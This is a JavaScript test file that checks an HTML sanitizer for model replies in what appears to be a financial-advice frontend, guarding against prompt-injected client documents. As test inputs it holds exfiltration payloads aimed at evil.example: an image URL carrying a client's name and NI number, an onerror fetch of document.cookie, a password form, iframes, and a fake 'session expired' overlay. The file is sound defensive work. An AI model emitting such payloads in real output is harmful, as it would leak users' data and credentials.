// sanitize: what a model reply may contain once it is HTML.
// Run:  node src/features/rich/sanitize.test.mjs   (from frontend/; preflight.py runs it)
//
// WHAT THIS PROTECTS. A reply comes from a model that has read client documents, and a
// document can carry instructions written to the model. The rule tested here: nothing
// in a reply can load from, or send to, another website when the reply is drawn, and
// nothing can restyle the page to imitate a button or a warning. Ordinary replies --
// headings, lists, tables with alignment, code with its Copy button, links -- come
// through exactly as before.
//
// TO PROVE IT CATCHES THE BUG: in richText.js, change `DOMPurify.sanitize(html, PURIFY)`
// back to `DOMPurify.sanitize(html, { ADD_ATTR: ["target"] })` -- most checks fail.

let PASS = 0, FAIL = 0, SKIP = 0;
const check = (name, cond, detail = "") => {
  if (cond) { PASS++; console.log("  ok   " + name); }
  else { FAIL++; console.log("  FAIL " + name + (detail ? "\n         " + detail : "")); }
};

let toBlocks = null;
try {
  const { JSDOM } = await import("jsdom");
  const dom = new JSDOM("<!doctype html><html><body></body></html>");
  globalThis.window = dom.window; globalThis.document = dom.window.document;
  ({ toBlocks } = await import("./richText.js"));
} catch (e) { toBlocks = null; }

if (!toBlocks) {
  SKIP++;
  console.log("  SKIP every check   (jsdom is not installed: run npm install in frontend/)");
  console.log(`\n${PASS} passed, ${FAIL} failed, ${SKIP} skipped`);
  process.exit(0);
}

const html = (md) => toBlocks(md, false).filter((b) => b.type === "html").map((b) => b.html).join("\n");
const frag = (h) => { const d = document.createElement("div"); d.innerHTML = h; return d; };
const EVIL = "evil.example";

console.log("\n-- nothing is fetched from another website --------------------------");
{
  const h = html("Here: ![client summary](https://evil.example/x.png?d=Jane+Smith+NI+AB123456C)");
  const d = frag(h);
  check("a markdown image from another site is not an <img>", !d.querySelector("img"), h);
  const a = d.querySelector("a.rt-image-link");
  check("…it is a plain link the person can choose to open", !!a && a.textContent === "Image: client summary", h);
  check("…opening in a new tab", a && a.getAttribute("target") === "_blank" && /noopener/.test(a.getAttribute("rel")), h);
}
{
  const h = html('Text <img src="https://evil.example/p.gif?q=secret" alt="x"> more');
  check("a raw <img> from another site is removed", !frag(h).querySelector("img") && h.includes("Image: x"), h);
}
{
  const h = html('<img src=x onerror="fetch(\'https://evil.example/\'+document.cookie)">');
  check("an <img> with an error handler leaves no image and no handler",
        !frag(h).querySelector("img") && !/onerror/i.test(h), h);
}
{
  const h = html("![dot](data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==)");
  check("a picture held in the reply itself is still shown", !!frag(h).querySelector("img[src^='data:image/png']"), h);
}
{
  const h = html('<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=">');
  check("an SVG data picture is not shown (SVG can carry its own links)", !frag(h).querySelector("img"), h);
}
for (const [name, src] of [
  ["<style> with a remote background", `<style>body{background:url(https://${EVIL}/s)}</style>hi`],
  ["<svg> with a remote <image>", `<svg><image href="https://${EVIL}/i.png"></image></svg>`],
  ["<video poster>", `<video poster="https://${EVIL}/v.png"></video>`],
  ["<audio src>", `<audio src="https://${EVIL}/a.mp3"></audio>`],
  ["<iframe>", `<iframe src="https://${EVIL}/"></iframe>`],
  ["<object>", `<object data="https://${EVIL}/"></object>`],
  ["<link rel=stylesheet>", `<link rel="stylesheet" href="https://${EVIL}/c.css">`],
  ["<input type=image>", `<input type="image" src="https://${EVIL}/b.png">`],
  ["<picture><source srcset>", `<picture><source srcset="https://${EVIL}/p.png"></picture>`],
  ["<base href>", `<base href="https://${EVIL}/">`],
  ["<meta refresh>", `<meta http-equiv="refresh" content="0;url=https://${EVIL}/">`],
]) {
  const h = html(name.includes("style") ? src : "x\n\n" + src);
  check(`${name} is removed`, !h.includes(EVIL), h);
}
{
  const h = html(`<a href="https://ok.example/" ping="https://${EVIL}/">a link</a>`);
  check("a link keeps its address but loses ping", h.includes("https://ok.example/") && !h.includes(EVIL), h);
}

console.log("\n-- nothing can post or run --------------------------------------------");
{
  const h = html(`<form action="https://${EVIL}/"><input type="text" name="pw"><button>Send</button></form>`);
  const d = frag(h);
  check("a form is removed", !d.querySelector("form") && !h.includes(EVIL), h);
  check("…and so is a text box", !d.querySelector("input"), h);
}
{
  const h = html(`<a href="javascript:alert(1)">click</a>`);
  check("a javascript: link has no javascript", !/javascript:/i.test(h), h);
}
{
  const h = html(`<p onclick="alert(1)">x</p><script>alert(1)</script>`);
  check("event handlers and scripts are removed", !/onclick|<script/i.test(h), h);
}

console.log("\n-- nothing can dress up the page --------------------------------------");
{
  const h = html(`<div style="position:fixed;inset:0;background:#fff;z-index:9999">Session expired. Enter your password:</div>`);
  check("an inline style that could cover the page is removed", !/style=/i.test(h), h);
}
{
  const h = html(`<span style="text-align:center;background:url(https://${EVIL}/)">x</span>`);
  check("a style that starts harmless but carries more is removed whole", !/style=/i.test(h) && !h.includes(EVIL), h);
}

console.log("\n-- ordinary replies are unchanged --------------------------------------");
{
  const h = html("| Asset | Value |\n|:---|---:|\n| ISA | 20,000 |");
  const d = frag(h);
  check("a table still draws", !!d.querySelector("table"), h);
  check("…with its column alignment", /text-align:\s*right/.test(h) && /text-align:\s*left/.test(h), h);
  check("…and its Copy table button", !!d.querySelector("button.rt-copy"), h);
}
{
  const h = html("```python\nprint('hi')\n```");
  const d = frag(h);
  check("a code block keeps its Copy button and the code to copy",
        !!d.querySelector("button.code-copy[data-code]"), h);
}
{
  const h = html("- [x] fact find received\n- [ ] risk profile");
  const d = frag(h);
  check("a task list keeps its tick boxes", d.querySelectorAll("input[type=checkbox]").length === 2, h);
}
{
  const h = html("## Recommendation\n\nSee [the FCA handbook](https://www.handbook.fca.org.uk/).\n\n**Bold** and *italic*.");
  const d = frag(h);
  check("headings, links, bold and italic are kept",
        !!d.querySelector("h4") && !!d.querySelector("a[href='https://www.handbook.fca.org.uk/']")
        && !!d.querySelector("strong") && !!d.querySelector("em"), h);
  check("links open in a new tab, without access to this page",
        d.querySelector("a").getAttribute("target") === "_blank" && /noopener/.test(d.querySelector("a").getAttribute("rel")), h);
}

console.log(`\n${PASS} passed, ${FAIL} failed${SKIP ? `, ${SKIP} skipped` : ""}`);
process.exit(FAIL ? 1 : 0);
